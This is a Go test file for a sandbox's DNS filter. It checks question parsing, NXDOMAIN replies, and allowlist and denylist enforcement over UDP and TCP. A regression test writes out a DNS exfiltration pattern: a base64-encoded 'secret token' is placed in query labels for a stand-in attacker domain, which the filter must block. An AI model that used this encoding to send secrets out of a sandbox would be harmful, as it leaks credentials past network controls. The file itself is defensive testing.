package netd

import (
	"bufio"
	"bytes"
	"encoding/binary"
	"net/netip"
	"strings"
	"testing"
	"time"

	"gvisor.dev/gvisor/pkg/tcpip/adapters/gonet"
	"gvisor.dev/gvisor/pkg/tcpip/network/ipv4"
)

// bedPolicy replaces the bed's policy with one built from s (the same gateway, no host addresses).
func bedPolicy(s Settings) bedOption {
	return func(c *Config) {
		p, err := NewPolicy(nil, netip.MustParseAddr(gatewayS), s)
		if err != nil {
			panic(err)
		}
		c.Policy = p
	}
}

// query2 is a query with two questions, which the filter cannot read.
func query2(name string) []byte {
	q := buildQuery(3, name)
	binary.BigEndian.PutUint16(q[4:], 2)
	return append(q, q[12:]...)
}

func TestParseQuestionAccepts(t *testing.T) {
	tests := []struct {
		name string
		msg  []byte
		want string
	}{
		{"plain", buildQuery(1, "api.example.test"), "api.example.test"},
		{"mixed case is folded", buildQuery(1, "API.Example.TEST"), "api.example.test"},
		{"root", []byte{0, 1, 1, 0, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 1, 0, 1}, ""}, // header, then the root name, type A, class IN
		{"single label", buildQuery(1, "localhost"), "localhost"},
	}
	for _, tc := range tests {
		name, end, err := ParseQuestion(tc.msg)
		if err != nil {
			t.Errorf("%s: %v", tc.name, err)
			continue
		}
		if name != tc.want {
			t.Errorf("%s: name %q, want %q", tc.name, name, tc.want)
		}
		if end != len(tc.msg) {
			t.Errorf("%s: the question ends at %d of %d", tc.name, end, len(tc.msg))
		}
	}
}

func TestParseQuestionRejects(t *testing.T) {
	ok := buildQuery(1, "a.example.test")
	pointer := append([]byte(nil), ok...)
	pointer[12] = 0xc0 // a compression pointer where the first label starts
	// a real 64-byte label, so the test passes only for the length rule, not for running past the message
	longLabel := append(append([]byte(nil), ok[:12]...), 64)
	longLabel = append(append(longLabel, strings.Repeat("x", 64)...), 0, 0, 1, 0, 1)
	tooLong := buildQuery(1, strings.Repeat(strings.Repeat("x", 63)+".", 5)+"com")
	dotInLabel := append([]byte(nil), ok...)
	dotInLabel[13] = '.'
	control := append([]byte(nil), ok...)
	control[13] = 0x07
	past := append([]byte(nil), ok...)
	past[12] = 50 // the label runs past the message
	truncated := ok[:len(ok)-2]
	none := append([]byte(nil), ok...)
	binary.BigEndian.PutUint16(none[4:], 0)
	tests := map[string][]byte{
		"two questions":        query2("a.example.test"),
		"no question":          none,
		"compression pointer":  pointer,
		"label over 63 bytes":  longLabel,
		"name over 255 bytes":  tooLong,
		"dot inside a label":   dotInLabel,
		"control character":    control,
		"label past the end":   past,
		"truncated type/class": truncated,
		"short message":        {1, 2, 3},
	}
	for what, m := range tests {
		if _, _, err := ParseQuestion(m); err == nil {
			t.Errorf("%s: accepted", what)
		}
	}
}

func TestNXDOMAINEchoesTheQuestionAndCarriesNoAnswers(t *testing.T) {
	q := buildQuery(0x4242, "secret.attacker.test")
	q[2] |= 0x01 // RD
	_, end, err := ParseQuestion(q)
	if err != nil {
		t.Fatal(err)
	}
	r := nxdomain(q, end)
	if binary.BigEndian.Uint16(r) != 0x4242 {
		t.Errorf("id %x", binary.BigEndian.Uint16(r))
	}
	flags := binary.BigEndian.Uint16(r[2:])
	if flags&0x8000 == 0 || flags&0xf != 3 || flags&0x0100 == 0 || flags&0x0080 == 0 {
		t.Errorf("flags %04x: want response, RD, RA, RCODE 3", flags)
	}
	if binary.BigEndian.Uint16(r[6:]) != 0 || binary.BigEndian.Uint16(r[8:]) != 0 || binary.BigEndian.Uint16(r[10:]) != 0 {
		t.Error("an NXDOMAIN carries answer, authority or additional records")
	}
	if !bytes.Equal(r[12:], q[12:end]) {
		t.Error("the question is not echoed")
	}
}

// The filter's effect on the upstream: a refused name is answered by the gateway and the upstream is never asked.
func TestToolRefusesUnlistedNamesWithoutAskingTheUpstream(t *testing.T) {
	b := newBed(t, bedPolicy(Settings{Level: LevelTool, Names: mustRules(t, "api.example.test")}))
	b.up.answers["api.example.test"] = netip.MustParseAddr(pubIP)
	b.up.answers["secret.attacker.test"] = netip.MustParseAddr(pubIP)
	u := gatewayUDP(t, b)
	defer u.Close()

	u.Write(buildQuery(1, "secret.attacker.test"))
	resp := readReply(t, u)
	if resp[3]&0xf != 3 {
		t.Errorf("a refused name got rcode %d, want NXDOMAIN", resp[3]&0xf)
	}
	if n := b.up.calls.Load(); n != 0 {
		t.Fatalf("the upstream was asked %d times for a name that is not in the tool set", n)
	}

	u.Write(buildQuery(2, "api.example.test"))
	resp = readReply(t, u)
	if a, ok := answerA(resp); !ok || a != netip.MustParseAddr(pubIP) {
		t.Errorf("an allowed name was not forwarded: %v %v", a, ok)
	}
	if n := b.up.calls.Load(); n != 1 {
		t.Errorf("the upstream was asked %d times, want 1 (the allowed name)", n)
	}
}

// A denied name is refused at every level, the internet level included: the query must not leave the sandbox.
func TestDeniedNameIsRefusedAtEveryLevelWithoutTheUpstream(t *testing.T) {
	for _, l := range []Level{LevelInternet, LevelLan, LevelTool} {
		b := newBed(t, bedPolicy(Settings{Level: l, Names: mustRules(t, "*.attacker.test"), Deny: mustRules(t, "*.attacker.test")}))
		u := gatewayUDP(t, b)
		u.Write(buildQuery(5, "x.attacker.test"))
		if resp := readReply(t, u); resp[3]&0xf != 3 {
			t.Errorf("level %s: a denied name got rcode %d", l, resp[3]&0xf)
		}
		u.Close()
		if n := b.up.calls.Load(); n != 0 {
			t.Errorf("level %s: the upstream was asked %d times for a denied name", l, n)
		}
	}
}

// At internet, names are resolved through the host as today.
func TestInternetForwardsUnlistedNames(t *testing.T) {
	b := newBed(t, bedPolicy(Settings{Level: LevelInternet}))
	b.up.answers["any.example.test"] = netip.MustParseAddr(pubIP)
	u := gatewayUDP(t, b)
	defer u.Close()
	u.Write(buildQuery(6, "any.example.test"))
	if a, ok := answerA(readReply(t, u)); !ok || a != netip.MustParseAddr(pubIP) {
		t.Errorf("internet: the name was not forwarded: %v %v", a, ok)
	}
}

// A question the filter cannot read is dropped at tool (no answer, no upstream call), and forwarded as today at internet.
func TestUnreadableQueryIsDroppedAtToolAndForwardedAtInternet(t *testing.T) {
	b := newBed(t, bedPolicy(Settings{Level: LevelTool, Names: mustRules(t, "api.example.test")}))
	u := gatewayUDP(t, b)
	u.Write(query2("api.example.test"))
	u.SetReadDeadline(time.Now().Add(400 * time.Millisecond))
	if _, err := u.Read(make([]byte, 512)); err == nil {
		t.Error("an unreadable query got an answer at tool")
	}
	u.Close()
	if n := b.up.calls.Load(); n != 0 {
		t.Errorf("the upstream was asked %d times for an unreadable query at tool", n)
	}

	b2 := newBed(t, bedPolicy(Settings{Level: LevelInternet}))
	u2 := gatewayUDP(t, b2)
	defer u2.Close()
	u2.Write(query2("api.example.test"))
	u2.SetReadDeadline(time.Now().Add(2 * time.Second))
	if _, err := u2.Read(make([]byte, 512)); err != nil {
		t.Errorf("internet: the query was not forwarded: %v", err)
	}
}

// The same guarantee over TCP, which a guest may use for large answers.
func TestToolRefusesUnlistedNamesOverTCPWithoutTheUpstream(t *testing.T) {
	b := newBed(t, bedPolicy(Settings{Level: LevelTool, Names: mustRules(t, "api.example.test")}))
	c, err := b.dial(gatewayS, 53)
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	writeFramed(c, buildQuery(9, "secret.attacker.test"))
	c.SetReadDeadline(time.Now().Add(3 * time.Second))
	resp, err := readFramed(bufio.NewReader(c))
	if err != nil {
		t.Fatalf("no reply over TCP: %v", err)
	}
	if resp[3]&0xf != 3 {
		t.Errorf("rcode %d over TCP, want NXDOMAIN", resp[3]&0xf)
	}
	if b.up.calls.Load()+b.up.tcpCalls.Load() != 0 {
		t.Error("the upstream was asked over TCP for a name that is not in the tool set")
	}
}

// gatewayUDP is a guest UDP socket connected to the gateway's port 53.
func gatewayUDP(t *testing.T, b *bed) *gonet.UDPConn {
	t.Helper()
	gw := fullAddr(gatewayS, 53)
	u, err := gonet.DialUDP(b.guest, nil, &gw, ipv4.ProtocolNumber)
	if err != nil {
		t.Fatal(err)
	}
	return u
}

func readReply(t *testing.T, u *gonet.UDPConn) []byte {
	t.Helper()
	u.SetReadDeadline(time.Now().Add(3 * time.Second))
	buf := make([]byte, 1024)
	n, err := u.Read(buf)
	if err != nil {
		t.Fatalf("no DNS reply: %v", err)
	}
	return buf[:n]
}

// The exfiltration regression: a process at level tool that encodes data in the labels of queries for a name it
// may not use gets NXDOMAIN for every one of them, over UDP and over TCP, and the upstream resolver, the only way
// the data could leave, is never asked.
func TestDNSExfiltrationRegression(t *testing.T) {
	b := newBed(t, bedPolicy(Settings{Level: LevelTool, Names: mustRules(t, "api.example.test")}))
	b.up.answers["api.example.test"] = netip.MustParseAddr(pubIP)
	u := gatewayUDP(t, b)
	defer u.Close()
	for i := 0; i < 50; i++ {
		leak := "c2VjcmV0LXRva2Vu" + strings.Repeat("a", i%7) + ".attacker.example"
		u.Write(buildQuery(uint16(100+i), leak))
		if resp := readReply(t, u); resp[3]&0xf != 3 {
			t.Fatalf("query %d for %s: rcode %d, want NXDOMAIN", i, leak, resp[3]&0xf)
		}
	}
	c, err := b.dial(gatewayS, 53)
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	writeFramed(c, buildQuery(200, "c2VjcmV0.attacker.example"))
	c.SetReadDeadline(time.Now().Add(3 * time.Second))
	if resp, err := readFramed(bufio.NewReader(c)); err != nil || resp[3]&0xf != 3 {
		t.Fatalf("the TCP query: %v %v", resp, err)
	}
	if n := b.up.calls.Load() + b.up.tcpCalls.Load(); n != 0 {
		t.Fatalf("the upstream resolver received %d queries for a name outside the tool set: the exfiltration channel is open", n)
	}
}
